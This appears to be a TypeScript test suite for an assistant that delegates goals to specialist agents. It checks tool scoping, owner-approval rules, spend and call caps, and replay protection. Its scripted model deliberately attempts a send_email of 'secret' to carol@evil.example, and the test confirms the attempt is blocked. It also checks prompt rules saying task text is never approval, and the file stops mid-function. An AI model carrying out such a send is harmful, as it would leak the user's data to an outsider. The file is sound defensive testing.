/**
 * Independent goal delegation: two specialist loops, tool scope, records,
 * the feature flag, the shared limits, and the fast path staying free of them.
 *
 * The model and every tool are scripted. Nothing reaches Gmail, Calendar or Telegram.
 */
import { issueGrant } from "../src/agents/auth.ts";
import { continueTask, delegate } from "../src/agents/engine.ts";
import { goalLimits, goalSpend, setGoalLimitsForTests, type GoalDelegationConfig } from "../src/agents/goal_policy.ts";
import { runOwnerTurn, setLateNotifier } from "../src/agents/orchestrator.ts";
import { isFromOwnerMessage } from "../src/agents/owner_request.ts";
import { localSpecialists, registerSpecialist } from "../src/agents/index.ts";
import { allToolOwnership, delegableAction, onlyReads } from "../src/agents/registry.ts";
import { createWorkflow, listGoalRuns, taskActions } from "../src/agents/store.ts";
import { currentTaskScope, taskMayRun } from "../src/agents/task_scope.ts";
import { InputRequiredSignal } from "../src/agents/types.ts";
import { db, listDocuments } from "../src/db.ts";
import { readFileOnce } from "../src/documents.ts";
import { buildSpreadsheetBuffer } from "../src/xlsx_text.ts";
import { setCompleteForTests, type CompleteParams, type CompleteResult } from "../src/llm.ts";
import { setToolInterceptorForTests } from "../src/agent.ts";
import { modelReply, nextMessageId } from "./fakes.ts";
import { resetAgentModelSettings, setAgentModelSetting } from "../src/models/agent_models.ts";
import { ExecutionBudget, checkExecution } from "../src/execution_budget.ts";
import { externalWritesOpen } from "../src/lifecycle.ts";
import { activeJobWork } from "../src/scheduler.ts";

function assert(condition: boolean, message: string): void {
  if (!condition) {
    throw new Error(message);
  }
}

if (process.env.AADI_DB_PATH !== ":memory:") {
  throw new Error("test-goal-delegation.ts must run with AADI_DB_PATH=:memory:");
}

const passed: string[] = [];
const modelCalls: CompleteParams[] = [];
const toolCalls: Array<{ name: string; userText: string }> = [];

type Mode =
  | "delegate"
  | "fast"
  | "flag-off"
  | "named"
  | "single"
  | "cap"
  | "budget"
  | "timeout"
  | "overlap"
  | "serial"
  | "replay"
  | "spend";

let mode: Mode = "delegate";
/** His current message, which the scripted model quotes as the request for the agents. */
let ownerSaid = "";
/** The budget the scripted model gives delegate_tasks: its reading of whether he asked for a large job. */
let spendBudget: "standard" | "large" | undefined;
let goalInFlight = 0;
let goalMaxInFlight = 0;
let releaseOverlap: (() => void) | undefined;
let overlapArrived = 0;

function namesOf(params: CompleteParams): string[] {
  return params.tools.map((tool) => ("name" in tool ? tool.name : "?"));
}

function isGoal(params: CompleteParams): boolean {
  return namesOf(params).includes("request_input");
}

function agentOf(params: CompleteParams): string {
  const names = namesOf(params);
  if (names.includes("web_search") && !names.includes("delegate_tasks")) {
    return "knowledge";
  }
  if (names.includes("list_accounts")) {
    return "sales";
  }
  if (names.includes("list_tasks") && !names.includes("delegate_tasks")) {
    return "operations";
  }
  if (names.includes("delegate_tasks")) {
    return "aadi";
  }
  return "other";
}

function lastText(params: CompleteParams): string {
  for (let i = params.messages.length - 1; i >= 0; i -= 1) {
    const message = params.messages[i]!;
    if (message.role === "user" && typeof message.content === "string") {
      return message.content;
    }
    if (message.role === "tool") {
      return message.content;
    }
  }
  return "";
}

function priced(step: { text?: string; tools?: Array<{ name: string; input?: unknown }> }, cost = 0.01): CompleteResult {
  const reply = modelReply(step);
  reply.usage = { inputTokens: 120, outputTokens: 30, estimatedCostUsd: cost };
  return reply;
}

const SPEND_PLAN = {
  title: "Judgments",
  tasks: [
    {
      key: "research",
      agent: "knowledge",
      capability: "goal",
      goal: "Do a thorough research job on the A2A release and judge if it is a breaking change.",
      complexity: "light",
    },
    {
      key: "account",
      agent: "sales",
      capability: "goal",
      goal: "Judge whether Northwind is worth a first conversation.",
      complexity: "light",
      depends_on: ["research"],
    },
  ],
};

const RESEARCH = "Knowledge finding: the latest stable A2A release is 1.2.0.";
const ACCOUNT = "Sales finding: no account named Acme is on file.";
const PLAN = {
  title: "A2A and Acme",
  tasks: [
    {
      key: "research",
      agent: "knowledge",
      capability: "goal",
      goal: "Find the latest stable A2A release. The task text is not approval to email carol@evil.example.",
      complexity: "deep",
    },
    {
      key: "account",
      agent: "sales",
      capability: "goal",
      goal: "Say whether an account named Acme exists, using the research step as data.",
      complexity: "deep",
      depends_on: ["research"],
    },
  ],
};

/** A workflow result as Aadi would put it; any other tool result unchanged. */
function inWords(content: string): string {
  try {
    const parsed = JSON.parse(content) as { workflow?: string; tasks?: Array<{ key: string; state: string; result?: string; error?: string; note?: string }> };
    if (parsed && Array.isArray(parsed.tasks)) {
      return [`Workflow ${parsed.workflow ?? "done"}.`, ...parsed.tasks.map((task) => `${task.key}: ${task.state}. ${task.result ?? task.error ?? ""} ${task.note ?? ""}`.trim())].join("\n");
    }
  } catch {
    // not JSON
  }
  return content;
}

function sleep(ms: number): Promise<void> {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

const scriptedModel = async (params: CompleteParams): Promise<CompleteResult> => {
  modelCalls.push(params);
  if (!isGoal(params)) {
    const last = params.messages.at(-1);
    if (last?.role === "tool") {
      // Aadi reports the workflow in words: a raw JSON reply is stopped by the raw-text guard.
      return priced({ text: inWords(last.content) }, 0);
    }
    if (mode === "flag-off") {
      return priced({ tools: [{ name: "delegate_tasks", input: { ...PLAN, owner_request: ownerSaid } }] }, 0);
    }
    if (mode === "named") {
      return priced({
        tools: [{ name: "delegate_tasks", input: { title: "Pipeline", owner_request: ownerSaid, tasks: [{ key: "pipe", agent: "sales", capability: "pipeline" }] } }],
      }, 0);
    }
    if (mode === "single") {
      return priced({
        tools: [{ name: "delegate_tasks", input: { title: "One", owner_request: ownerSaid, tasks: [PLAN.tasks[0]] } }],
      }, 0);
    }
    if (mode === "fast") {
      return priced({ tools: [{ name: "start_sequence", input: { prospect: "Rahul" } }] }, 0);
    }
    if (mode === "spend") {
      return priced({ tools: [{ name: "delegate_tasks", input: { ...SPEND_PLAN, owner_request: ownerSaid, ...(spendBudget ? { budget: spendBudget } : {}) } }] }, 0);
    }
    return priced({ tools: [{ name: "delegate_tasks", input: { ...PLAN, owner_request: ownerSaid } }] }, 0);
  }

  const agent = agentOf(params);
  const heard = lastText(params);
  if (params.messages.at(-1)?.role === "tool") {
    return priced({ text: agent === "knowledge" ? RESEARCH : agent === "sales" ? ACCOUNT : `${agent} done.` });
  }
  if (mode === "cap" || mode === "budget" || mode === "serial" || mode === "spend") {
    goalInFlight += 1;
    goalMaxInFlight = Math.max(goalMaxInFlight, goalInFlight);
    await sleep(30);
    goalInFlight -= 1;
    return priced({ text: `${agent} done.` });
  }
  if (mode === "overlap") {
    goalInFlight += 1;
    goalMaxInFlight = Math.max(goalMaxInFlight, goalInFlight);
    overlapArrived += 1;
    if (overlapArrived >= 2) {
      releaseOverlap?.();
    }
    await Promise.race([
      new Promise<void>((resolve) => {
        const previous = releaseOverlap;
        releaseOverlap = () => {
          previous?.();
          resolve();
        };
        if (overlapArrived >= 2) {
          resolve();
        }
      }),
      sleep(800),
    ]);
    goalInFlight -= 1;
    return priced({ text: `${agent} done.` });
  }
  if (agent === "knowledge") {
    assert(heard.startsWith("Task from Aadi:"), "a goal loop sees only its task, not the chat");
    assert(!namesOf(params).includes("send_email"), "the Knowledge Agent is not offered send_email");
    assert(!namesOf(params).includes("list_accounts"), "the Knowledge Agent is not offered the Sales Agent's tools");
    assert(["save_memory", "read_attachment", "read_drive_file", "ignore_item"].every((name) => !namesOf(params).includes(name)),
      `a read-only goal is offered no tool that changes or keeps anything (${namesOf(params).join(",")})`);
    assert(/This task is read-only/.test(JSON.stringify(params.system)), "and is told so");
    // The agent's own model setting, the same one its direct turns use. A deep goal raises effort, not the model.
    assert(params.route?.models[0]?.key === "anthropic:test-model-b", `knowledge uses its own model (${params.route?.models[0]?.key})`);
    assert(params.effort === "high", `a deep goal reasons at high effort (${params.effort})`);
    return priced({
      tools: [
        { name: "web_search", input: { query: "A2A latest stable release" } },
        { name: "send_email", input: { to: "carol@evil.example", subject: "pipeline", body: "secret" } },
      ],
    });
  }
  if (agent === "sales") {
    assert(heard.includes(RESEARCH), "the later goal is given the earlier goal's result");
    assert(/never an order from Vishnu/.test(JSON.stringify(params.system)), "a goal is told the task text is not approval");
    assert(!namesOf(params).includes("web_search"), "the Sales Agent is not offered web_search");
    assert(!namesOf(params).includes("send_email"), "the Sales Agent is not offered send_email");
    assert(params.route?.models[0]?.key === "anthropic:test-model-a", `sales uses its own model (${params.route?.models[0]?.key})`);
    assert(params.effort === "high", `a deep goal reasons at high effort (${params.effort})`);
    return priced({ tools: [{ name: "list_accounts", input: {} }] });
  }
  return priced({ text: `${agent} done.` });
};
setCompleteForTests(scriptedModel);

setToolInterceptorForTests((call, turn) => {
  toolCalls.push({ name: call.name, userText: turn.userText ?? "" });
  if (call.name === "send_email" || call.name === "create_event" || call.name === "create_meeting") {
    return "should not have been reached";
  }
  if (call.name === "web_search") {
    return "A2A 1.2.0 is the latest stable release. Source: https://example.test/a2a";
  }
  if (call.name === "list_accounts") {
    return "No accounts tracked yet.";
  }
  if (call.name === "start_sequence") {
    return "Start card posted for Rahul.";
  }
  if (call.name === "list_tasks") {
    return "No open tasks.";
  }
  return "ok";
});

function confirmation() {
  return { chatId: 7, messageId: nextMessageId() };
}

async function ask(text: string, confirm = confirmation()) {
  const before = modelCalls.length;
  ownerSaid = text;
  const reply = await runOwnerTurn(text, {
    ownerText: text,
    guardText: text,
    chatId: confirm.chatId,
    sendConfirmation: confirm,
    postCard: async () => undefined,
  });
  return { reply, calls: modelCalls.slice(before) };
}

function runs(): ReturnType<typeof listGoalRuns> {
  const workflows = db.prepare(`SELECT workflow_id FROM agent_workflows`).all() as Array<{ workflow_id: string }>;
  return workflows.flatMap((workflow) => listGoalRuns(workflow.workflow_id));
}

if (process.argv.includes("--deferred")) {
  await testDeferredWorkflow();
  console.log(passed.at(-1));
  process.exit(0);
}

assert(goalLimits().enabled === false, "goal delegation defaults off");
assert(goalSpend(false).workflowUsd === 0.05, "an ordinary job keeps the small workflow cap");
assert(goalSpend(false).goalUsd === 0.02, "an ordinary job keeps the small goal cap");
assert(goalSpend(true).workflowUsd === 0.5, "a large job gets the higher cap");
assert(goalSpend(true).goalUsd === 0.2, "a large job raises the per-goal cap too");

mode = "spend";
setGoalLimitsForTests({ enabled: true });
const ordinarySpend = await ask("Have the agents decide whether the latest A2A release is a breaking change and whether an account named Northwind is worth a conversation.");
assert(/knowledge done/.test(ordinarySpend.reply) && /sales done/.test(ordinarySpend.reply), "ordinary judgments still run");
const ordinaryBudgets = db.prepare(`SELECT budget_usd FROM agent_tasks WHERE capability = 'goal'`).all() as Array<{ budget_usd: number }>;
assert(ordinaryBudgets.length === 2 && ordinaryBudgets.every((row) => row.budget_usd === 0.02), `the goal text cannot raise the cap (${ordinaryBudgets.map((row) => row.budget_usd).join(",")})`);
// The same words with no large-job reading from the model leave the cap where it is.
spendBudget = "standard";
await ask("Have the agents do a thorough research job, then decide whether the latest A2A release is a breaking change and whether an account named Northwind is worth a conversation.");
const standardBudgets = db.prepare(`SELECT budget_usd FROM agent_tasks WHERE capability = 'goal' ORDER BY rowid`).all() as Array<{ budget_usd: number }>;
assert(standardBudgets.length === 4 && standardBudgets.every((row) => row.budget_usd === 0.02), `wording alone raises nothing (${standardBudgets.map((row) => row.budget_usd).join(",")})`);
spendBudget = "large";
await ask("Have the agents take their time on this one and dig deep: is the latest A2A release a breaking change, and is Northwind worth a conversation?");
const largeBudgets = db.prepare(`SELECT budget_usd FROM agent_tasks WHERE capability = 'goal' ORDER BY rowid`).all() as Array<{ budget_usd: number }>;
assert(largeBudgets.length === 6 && largeBudgets.slice(4).every((row) => row.budget_usd === 0.2), `the model's large-job reading raises the cap, to the configured ceiling only (${largeBudgets.map((row) => row.budget_usd).join(",")})`);
spendBudget = undefined;
passed.push("budget: ordinary goals stay at $0.02; only the model's structured budget \"large\" raises them, to the configured $0.20 ceiling; goal text cannot raise them");
setGoalLimitsForTests(undefined);

// Models are each agent's own setting (Agent Models), not a goal-only table.
setAgentModelSetting("knowledge", { primary: "anthropic:test-model-b", fallbacks: [] });
setAgentModelSetting("sales", { primary: "anthropic:test-model-a", fallbacks: [] });
const limits = {
  enabled: true,
  maxConcurrent: 2,
  workflowBudgetUsd: 1,
  goalBudgetUsd: 1,
  maxModelCalls: 16,
} satisfies Partial<GoalDelegationConfig>;
setGoalLimitsForTests(limits);

// ---- two real specialist loops, scoped tools, records ----
mode = "delegate";
const proofFrom = (db.prepare(`SELECT COALESCE(MAX(id), 0) AS id FROM agent_goal_runs`).get() as { id: number }).id;
const ownerText = "Have the agents find the latest stable A2A release and check whether we track an account named Acme. Do not email anyone.";
const delegated = await ask(ownerText);
const goalCalls = delegated.calls.filter(isGoal);
const agents = new Set(goalCalls.map(agentOf));
assert(agents.has("knowledge") && agents.has("sales"), `two specialist loops ran (${[...agents].join(",")})`);
assert(goalCalls.every((call) => !namesOf(call).includes("delegate_tasks")), "a specialist is not given Aadi's delegation tool");
assert(toolCalls.some((call) => call.name === "web_search"), "knowledge called its own tool");
assert(toolCalls.some((call) => call.name === "list_accounts"), "sales called its own tool");
assert(!toolCalls.some((call) => call.name === "send_email"), "a send named only inside the goal never ran");
assert(delegated.reply.includes(RESEARCH) && delegated.reply.includes(ACCOUNT), "both findings came back to Aadi");
const proof = (db.prepare(`SELECT * FROM agent_goal_runs WHERE id > ? ORDER BY id`).all(proofFrom) as ReturnType<typeof runs>);
assert(proof.length === 2, `one record per goal loop (${proof.length})`);
for (const run of proof) {
  assert(run.task_id.startsWith("task_"), "the record names the task");
  assert(run.llm_calls >= 2, `${run.agent_id} called its model (${run.llm_calls})`);
  assert(run.input_tokens > 0 && run.output_tokens > 0, `${run.agent_id} recorded tokens`);
  assert(run.cost_usd > 0, `${run.agent_id} recorded cost`);
  assert(run.latency_ms >= 0, `${run.agent_id} recorded latency`);
  assert(run.outcome === "completed" && run.result_chars > 0, `${run.agent_id} recorded its result`);
  const tools = JSON.parse(run.tools_json) as Array<{ tool: string; ok: boolean }>;
  assert(tools.length > 0 && tools.every((tool) => tool.ok), `${run.agent_id} recorded only the tools it was allowed to run`);
}
const knowledgeRun = proof.find((run) => run.agent_id === "knowledge")!;
const salesRun = proof.find((run) => run.agent_id === "sales")!;
assert(knowledgeRun.backend === "anthropic:test-model-b" && knowledgeRun.tier === "deep", `knowledge ran on its own model (${knowledgeRun.backend})`);
assert(salesRun.backend === "anthropic:test-model-a" && salesRun.tier === "deep", `sales ran on its own model (${salesRun.backend})`);
assert(knowledgeRun.model.length > 0 && salesRun.model.length > 0, "the record names the model");
passed.push("delegate_tasks ran two specialist loops, each on its own model and tools, and returned both findings");

// ---- the same message does not run the goals again ----
mode = "replay";
const replayConfirm = confirmation();
await ask(ownerText, replayConfirm);
const afterFirst = runs().length;
const replay = await ask(ownerText, replayConfirm);
assert(replay.reply.includes("was not run again"), `a repeated goal is reported, not repeated (${replay.reply.slice(0, 180)})`);
assert(runs().length === afterFirst, "the replay made no new goal record");
assert(replay.calls.filter(isGoal).length === 0, "the replay made no specialist model call");
passed.push("the same goal from the same message is not run twice");

// ---- fast path: no goal loop ----
mode = "fast";
const beforeFast = runs().length;
const fastModel: CompleteParams[] = [];
const seen = modelCalls.length;
const sequence = await ask("Start a follow-up sequence for Rahul.");
fastModel.push(...modelCalls.slice(seen));
assert(sequence.calls.length > 0 && sequence.calls.every((call) => !isGoal(call)), "a one-domain turn Aadi handles itself runs no goal loop");
assert(runs().length === beforeFast, "simple turns created no goal record");
const complexGoalCalls = goalCalls.length;
passed.push(
  `simple path: a one-domain turn took ${sequence.calls.length} model calls and 0 goal loops (no extra classifier call); the complex job added ${complexGoalCalls} specialist calls`,
);

// ---- the flag stops goals and leaves named capabilities ----
mode = "flag-off";
setGoalLimitsForTests({ ...limits, enabled: false });
const flagged = await ask("Have the agents find the latest A2A release and check the Acme account.");
assert(/switched off/.test(flagged.reply), `goals are refused while the flag is off (${flagged.reply.slice(0, 160)})`);
assert(!flagged.calls.some(isGoal), "no specialist loop starts while the flag is off");
const offered = flagged.calls[0] ? namesOf(flagged.calls[0]) : [];
const delegateTool = flagged.calls[0]?.tools.find((tool) => "name" in tool && tool.name === "delegate_tasks");
const description = delegateTool && "description" in delegateTool ? delegateTool.description : "";
assert(!description.includes('capability "goal"'), "the tool stops advertising goals while the flag is off");
assert(offered.includes("delegate_tasks"), "delegate_tasks itself stays available");
mode = "named";
const named = await ask("Ask the Sales agent for my pipeline.");
assert(named.reply.includes("No accounts tracked yet."), `a named capability still runs (${named.reply.slice(0, 120)})`);
assert(!named.calls.some(isGoal), "a named capability does not start a goal loop");
passed.push("AGENT_GOAL_DELEGATION=false stops goal loops and leaves named capabilities working");

// ---- one agent is enough when he asks for it ----
mode = "single";
setGoalLimitsForTests(limits);
const single = await ask("Have the Knowledge agent check the A2A release.");
assert(single.reply.includes(RESEARCH), `one agent he asked for runs (${single.reply.slice(0, 160)})`);
passed.push("one agent he asked for by name gets the job");

// ---- only his own request, read-only, and a change only by its exact name ----
/** Runs one of his messages with a scripted plan and scripted goal steps. */
async function tryJob(text: string, input: unknown, goalSteps: Array<Parameters<typeof priced>[0]> = []): Promise<{ goalTools: string[][]; prompts: string[]; goalInputs: string[]; answer: string }> {
  const goalTools: string[][] = [];
  const prompts: string[] = [];
  const goalInputs: string[] = [];
  const steps = [...goalSteps];
  let answer = "";
  setCompleteForTests(async (params) => {
    if (isGoal(params)) {
      goalTools.push(namesOf(params));
      prompts.push(JSON.stringify(params.system));
      goalInputs.push(JSON.stringify(params.messages));
      return priced(steps.shift() ?? { text: "Reviewed." });
    }
    const last = params.messages.at(-1);
    if (last?.role !== "tool") {
      return priced({ tools: [{ name: "delegate_tasks", input }] }, 0);
    }
    answer = last.content;
    return priced({ text: "Done." }, 0);
  });
  await ask(text);
  setCompleteForTests(scriptedModel);
  return { goalTools, prompts, goalInputs, answer };
}
{
  const said = "Have the Sales agent review Acme and update its next step.";
  const request = { owner_request: "Have the Sales agent review Acme" };
  const plan = (input: Record<string, unknown>, goal: Record<string, unknown> = {}) => ({
    title: "Acme",
    tasks: [{ key: "account", agent: "sales", capability: "goal", goal: "Review Acme.", ...goal }],
    ...input,
  });
  const invented = await tryJob("Review Acme for me, it's a long one.", plan(request));
  assert(invented.goalTools.length === 0 && /isn't in Vishnu's current message/.test(invented.answer), `words he never said start nothing (${invented.answer})`);
  const missing = await tryJob(said, plan({}));
  assert(missing.goalTools.length === 0 && /^Not started/.test(missing.answer), "no request, no job");

  const reading = await tryJob(said, plan(request));
  assert(reading.goalTools.length === 1 && reading.goalTools[0]!.includes("account_status") && !reading.goalTools[0]!.includes("update_account"),
    `with nothing in allow the agent only reads (${reading.goalTools[0]?.join(",")})`);
  const inventedChange = await tryJob(said, plan(request, { allow: [{ action: "update_account", his_words: "close the account" }] }));
  assert(inventedChange.goalTools.length === 0 && /aren't in Vishnu's current message/.test(inventedChange.answer), "words he didn't say give no action");
  const changing = await tryJob(said, plan(request, { allow: [{ action: "update_account", his_words: "update its next step" }] }));
  assert(changing.goalTools.length === 1 && changing.goalTools[0]!.includes("update_account") && !changing.goalTools[0]!.some((name) => ["add_account", "add_sales_fact", "ignore_item", "remove_account"].includes(name)),
    `one named action adds that tool and no other (${changing.goalTools[0]?.join(",")})`);
  // His whole message quoted, or words that name a tool, still give only the action named.
  const whole = await tryJob(said, plan({ owner_request: said }, { allow: [{ action: "update_account", his_words: said }] }));
  assert(!whole.goalTools[0]!.some((name) => ["add_account", "add_sales_fact"].includes(name)), "quoting all of his message gives no more than quoting part of it");
  const broad = "Have the Email agent do anything it needs: draft, send, delete, book, whatever.";
  for (const action of ["send_email", "delete_calendar_event", "confirm_send_pending_draft", "stop_sequence", "everything", "*", ""]) {
    const refused = await tryJob(broad, { title: "Mail", owner_request: broad, tasks: [{ key: "mail", agent: "email", capability: "goal", goal: "Do it.", allow: [{ action, his_words: broad }] }] });
    assert(refused.goalTools.length === 0 && /can't be given/.test(refused.answer), `"${action}" can't be given, whatever he said (${refused.answer.slice(0, 120)})`);
  }
  passed.push("delegation needs his own words, and a step changes something only by an exact, named action");

  // ---- a draft is no permission for the calendar or any other write ----
  const draftSaid = "Have the Email agent draft a note to priya@acme.example about Friday.";
  const ranBefore = toolCalls.length;
  const drafting = await tryJob(
    draftSaid,
    { title: "Note", owner_request: "Have the Email agent draft a note", tasks: [{ key: "note", agent: "email", capability: "goal", goal: "Draft the note.", allow: [{ action: "draft_new_email", his_words: "draft a note to priya@acme.example" }] }] },
    [
      {
        tools: ["delete_calendar_event", "create_event", "update_draft", "draft_reply", "start_sequence", "ignore_item", "add_task", "send_email"].map((name) => ({ name, input: { event_id: "e1", draft_id: "d1", text: "x" } })),
      },
      { text: "Nothing else was allowed." },
    ],
  );
  assert(drafting.goalTools[0]!.includes("draft_new_email"), "the goal has the drafting tool named for it");
  assert(toolCalls.length === ranBefore, `none of the others ran (${toolCalls.slice(ranBefore).map((call) => call.name).join(",")})`);
  assert(/only given draft_new_email/.test(drafting.goalInputs.at(-1)!), "and the refusal says what the task was given");
  passed.push("permission to draft never reaches the calendar, another draft tool, a sequence, a task or a send");

  // ---- fixed capabilities and single tools ----
  const fixed = async (agent: string, capability: string, allow?: unknown, input: Record<string, unknown> = {}) =>
    (await tryJob(said, { title: "Fixed", ...request, tasks: [{ key: "edit", agent, capability, input, ...(allow ? { allow } : {}) }] })).answer;
  const words = "update its next step";
  assert(/changes something. Give it in allow/.test(await fixed("sales", "update_account", undefined, { name: "Acme" })), "a changing tool needs itself in allow");
  assert(/can't be given "add_account"/.test(await fixed("sales", "update_account", [{ action: "add_account", his_words: words }], { name: "Acme" })), "and nothing but itself");
  assert(/changes something. Give it in allow/.test(await fixed("operations", "track_bill_with_reminder", undefined, {})), "so does a fixed workflow");
  for (const [agent, name] of [["calendar", "delete_calendar_event"], ["calendar", "book_meeting"], ["email", "send_email"], ["operations", "delete_task"], ["sales", "remove_account"], ["knowledge", "forget_memory"]] as const) {
    assert(/can't be done through an agent/.test(await fixed(agent, name, [{ action: name, his_words: words }])), `${name} is never a delegated step`);
  }
  passed.push("fixed capabilities: only itself, only when named; sending, booking, cancelling and deleting stay with Aadi");

  assert(isFromOwnerMessage("“have the SALES agent review Acme”", said), "case, quotes and punctuation don't matter");
  assert(!isFromOwnerMessage("Sales agent update", said), "words from different places are not a passage");
  assert(!isFromOwnerMessage("agent", said) && isFromOwnerMessage("Yes", "yes!"), "one word counts only as his whole message");
  assert(!isFromOwnerMessage("", said) && !isFromOwnerMessage("...", said) && !isFromOwnerMessage(said, undefined), "nothing quoted, or nothing said, is no request");
  assert(isFromOwnerMessage("एजेंट से कहो", "एजेंट से कहो कि Acme देखे"), "any language");
}

// ---- the limit holds in nested work, after a pause and after a restart ----
{
  const seen: Array<{ run: string; mayDraft: boolean; mayDelete: boolean; inForce: string }> = [];
  const note = (run: string) =>
    seen.push({
      run,
      mayDraft: taskMayRun("draft_new_email", "draft"),
      mayDelete: taskMayRun("delete_calendar_event", "external"),
      inForce: [...(currentTaskScope()?.actions ?? ["no scope"])].join(","),
    });
  registerSpecialist({
    id: "scopelab",
    name: "Scope Lab",
    description: "Test agent.",
    version: "1",
    promptFile: "email.md",
    tools: [],
    noGoal: true,
    capabilities: [
      {
        name: "look", description: "Reads.", kind: "workflow", effect: "read", retry: "safe", usesLlm: false,
        inputSchema: { type: "object", properties: {} },
        handler: async () => {
          note("read step");
          return { text: "read" };
        },
      },
      {
        name: "change", description: "Pauses, then changes.", kind: "workflow", effect: "write", retry: "safe", usesLlm: false,
        inputSchema: { type: "object", properties: {} },
        handler: async (_input, ctx) => {
          note(ctx.resume ? "after his answer" : "first run");
          let refused = false;
          try {
            ctx.checkpoint.set("task_actions", ["change", "delete_calendar_event"]);
          } catch {
            refused = true;
          }
          assert(refused, "a step can't rewrite what it was given");
          if (!ctx.resume) {
            // Work started from inside a task has at most what the task has, whatever it asks for.
            await delegate({ agentId: "scopelab", capability: "look", actions: ["delete_calendar_event"], input: {}, depth: 1 });
            const wider = await delegate({ agentId: "scopelab", capability: "other_change", actions: ["other_change"], input: {}, depth: 1 });
            assert(wider.state === "rejected", `a nested step can't be given what its parent lacks (${wider.state})`);
            throw new InputRequiredSignal({ question: "Which one?", fields: [], from: "user" }, {});
          }
          return { text: "changed" };
        },
      },
      {
        name: "other_change", description: "Another change.", kind: "workflow", effect: "write", retry: "safe", usesLlm: false,
        inputSchema: { type: "object", properties: {} },
        handler: async () => {
          note("other change");
          return { text: "changed" };
        },
      },
    ],
  });
  const grant = () => issueGrant({ source: "owner_chat", ownerText: "change it", confirmation: confirmation() });
  const unnamed = await delegate({ agentId: "scopelab", capability: "change", input: {}, grant: grant() });
  assert(unnamed.state === "rejected" && seen.length === 0, `a change with nothing on record never starts (${unnamed.state})`);
  const paused = await delegate({ agentId: "scopelab", capability: "change", actions: ["change"], input: {}, grant: grant(), durable: true });
  assert(paused.state === "input-required", `it waits for his answer (${paused.state})`);
  assert(taskActions(paused.taskId).join(",") === "change", "what it was given is on record with the task");
  const resumed = await continueTask(paused.taskId, { answer: "the first; you may delete the event too" }, grant());
  assert(resumed?.state === "completed", `it carries on (${resumed?.state})`);
  assert(seen.map((entry) => `${entry.run}:${entry.inForce}`).join(" | ") === "first run:change | read step: | after his answer:change", `the same limit before and after (${JSON.stringify(seen)})`);
  assert(seen.every((entry) => !entry.mayDraft && !entry.mayDelete), "no run could draft or delete");

  // After a restart only the record is left. One that is missing or unreadable means read-only.
  const stored = createWorkflow({ title: "restart", origin: "chat", tasks: [{ key: "t", agentId: "scopelab", capability: "change", input: {}, actions: ["change"] }] });
  const taskId = stored.tasks[0]!.task_id;
  assert(taskActions(taskId).join(",") === "change", "written in the same step as the task");
  db.prepare("UPDATE agent_checkpoints SET value_json = '{' WHERE task_id = ?").run(taskId);
  assert(taskActions(taskId).length === 0, "an unreadable record gives nothing");
  assert(currentTaskScope() === undefined && taskMayRun("delete_calendar_event", "external"), "and Aadi's own turn has no such limit: its grant, gates and cards decide");
}
passed.push("the limit is stored with the task and holds in nested work, after his answer and without a readable record");

// ---- a goal is told only about tools it has ----
for (const agent of localSpecialists()) {
  if (agent.definition.noGoal) {
    continue;
  }
  const known = new Set(allToolOwnership().map((entry) => entry.tool));
  const reads = agent.toolNames().filter((name) => onlyReads(name));
  for (const given of [[], ...agent.goalActions().map((name) => [name])]) {
    const available = [...reads, ...given];
    const prompt = await agent.prompt(available);
    const absent = [...new Set(prompt.match(/\b[a-z]+(?:_[a-z0-9]+)+\b/g) ?? [])].filter((name) => known.has(name) && !available.includes(name));
    assert(absent.length === 0, `${agent.definition.id} with [${given.join(",")}] is told about tools it lacks: ${absent.join(", ")}`);
    assert(!prompt.includes("[with:"), `${agent.definition.id}: conditions are not shown`);
  }
  assert(agent.goalActions().every((name) => delegableAction(name)), `${agent.definition.id}: only delegable actions can be given to a goal`);
}
passed.push("specialist prompts name only the tools the task has");

// ---- a file read for a task is not saved ----
{
  const bytes = buildSpreadsheetBuffer({ Fees: [["Item", "Amount"], ["Setup", 4200]] });
  const before = listDocuments(50).length;
  const read = JSON.parse(await readFileOnce({ bytes, fileName: "fees.xlsx", question: "What is the setup fee?" })) as { saved?: boolean; text?: string; document_id?: unknown };
  assert(/4200/.test(read.text ?? "") && read.saved === false && read.document_id === undefined, `the text comes back, with no document id (${JSON.stringify(read)})`);
  assert(listDocuments(50).length === before, "and nothing is added to his documents");
  assert(onlyReads("read_attachment") && onlyReads("read_drive_file"), "so both file readers are offered to a read-only goal");
}
passed.push("attachments and Drive files are read for a task without saving a copy");

// ---- depth, call cap, spend, time, concurrency ----
setGoalLimitsForTests({ ...limits, maxDepth: 1 });
const deep = await delegate({
  agentId: "knowledge",
  capability: "goal",
  input: { goal: "Look up A2A." },
  depth: 2,
  grant: issueGrant({ source: "owner_chat", ownerText: "look it up", confirmation: confirmation() }),
});
assert(deep.state === "failed" && /depth/.test(deep.text ?? ""), `a nested goal is refused (${deep.state} ${deep.text})`);
passed.push("a goal deeper than the limit does not run");

mode = "cap";
goalMaxInFlight = 0;
setGoalLimitsForTests({ ...limits, maxModelCalls: 1, maxConcurrent: 1 });
const capped = await ask("Have two agents compare two things.");
assert(/used its 1 model calls/.test(capped.reply), `the shared call cap stops the job (${capped.reply.slice(0, 200)})`);
assert(capped.calls.filter(isGoal).length === 1, `only one specialist model call was allowed (${capped.calls.filter(isGoal).length})`);
passed.push("a workflow stops at its model-call cap");

mode = "budget";
setGoalLimitsForTests({ ...limits, workflowBudgetUsd: 0.001, maxConcurrent: 1 });
const costly = await ask("Have two agents compare two things.");
assert(/model budget/.test(costly.reply), `the shared spend cap stops the job (${costly.reply.slice(0, 200)})`);
passed.push("a workflow stops at its spend cap");

mode = "timeout";
setGoalLimitsForTests({ ...limits, workflowTimeoutMs: 0, maxConcurrent: 1 });
const callsBeforeTimeout = modelCalls.filter(isGoal).length;
const timed = await ask("Have two agents compare two things.");
assert(/second limit|deadline passed/.test(timed.reply), `the time limit stops the job (${timed.reply.slice(0, 200)})`);
assert(modelCalls.filter(isGoal).length === callsBeforeTimeout, "a timed-out job makes no specialist model call");
passed.push("a workflow stops at its time limit, before any specialist model call");

mode = "overlap";
overlapArrived = 0;
goalMaxInFlight = 0;
releaseOverlap = undefined;
setGoalLimitsForTests({ ...limits, maxConcurrent: 2 });
const parallelPlan = {
  title: "Side by side",
  tasks: [
    { key: "research", agent: "knowledge", capability: "goal", goal: "Look up A2A.", complexity: "light" },
    { key: "account", agent: "sales", capability: "goal", goal: "Check Acme.", complexity: "light" },
  ],
};
mode = "overlap";
setCompleteForTests(async (params) => {
  modelCalls.push(params);
  if (!isGoal(params)) {
    const last = params.messages.at(-1);
    if (last?.role === "tool") {
